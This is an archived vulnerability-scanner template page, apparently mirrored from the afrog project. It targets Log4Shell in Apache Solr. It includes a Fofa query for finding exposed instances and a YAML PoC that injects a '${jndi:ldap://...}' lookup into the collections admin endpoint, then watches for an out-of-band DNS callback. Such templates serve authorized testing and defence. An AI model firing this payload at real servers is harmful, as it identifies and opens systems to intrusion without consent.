---
title: 'solr-log4j-rce: Apache Solr Log4j Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Solr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/solr-log4j-rce.yaml
biupoc_url: https://poc.biu.life/ti/Z7V8dg-RochKhNlegA1WlcpMkLCFjE1bC3m5l--ZB3Id_e9gcpN7mIkQe9It0qj6vHFbJAai0ahlymHUB3oP3AJOXQa9wlQuApO2
references:
- https://issues.apache.org/jira/browse/SOLR-16775
- https://docs.escape.tech/documentation/reference/vulnerabilities/apache_solr_log4j_rce/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-solr-log4j-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/apache-solr-log4shell-rce
- https://solr.apache.org/security.html#apache-solr-affected-by-apache-log4j-cve-2021-44228
- https://www.ibm.com/support/pages/security-bulletin-log4j-remote-code-execution-vulnerability-apache-solr-and-logstash-shipped-ibm-operations-analytics-log-analysis-cve-2021-44228
- https://medium.com/@dextor928/apache-solr-running-with-default-credentials-leading-to-log4j-vulnerability-da50285bc536
- https://www.tenable.com/plugins/nessus/168496
- https://zeropath.com/blog/cve-2021-44228-log4shell-log4j-rce
- https://github.com/projectdiscovery/nuclei-templates/issues/7238
---

# solr-log4j-rce: Apache Solr Log4j Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Z7V8dg-RochKhNlegA1WlcpMkLCFjE1bC3m5l--ZB3Id_e9gcpN7mIkQe9It0qj6vHFbJAai0ahlymHUB3oP3AJOXQa9wlQuApO2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Solr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="APACHE-Solr"

## PoC

```yaml
id: solr-log4j-rce

info:
  name: Apache Solr Log4j Remote Code Execution
  author: zan8in
  severity: critical
  verified: true
  description: |
    Fofa: app="APACHE-Solr"
  created: 2023/06/09

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /solr/admin/collections?action=${jndi:ldap://{{oobDNS}}}&wt=json
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_solr-log4j-rce-apache-solr-log4j-remote-code-execution.yaml`](../../pocs/2025/2025_solr-log4j-rce-apache-solr-log4j-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/solr-log4j-rce.yaml
- https://issues.apache.org/jira/browse/SOLR-16775
- https://docs.escape.tech/documentation/reference/vulnerabilities/apache_solr_log4j_rce/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-solr-log4j-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/apache-solr-log4shell-rce
- https://solr.apache.org/security.html#apache-solr-affected-by-apache-log4j-cve-2021-44228
- https://www.ibm.com/support/pages/security-bulletin-log4j-remote-code-execution-vulnerability-apache-solr-and-logstash-shipped-ibm-operations-analytics-log-analysis-cve-2021-44228
- https://medium.com/@dextor928/apache-solr-running-with-default-credentials-leading-to-log4j-vulnerability-da50285bc536
- https://www.tenable.com/plugins/nessus/168496
- https://zeropath.com/blog/cve-2021-44228-log4shell-log4j-rce
- https://github.com/projectdiscovery/nuclei-templates/issues/7238
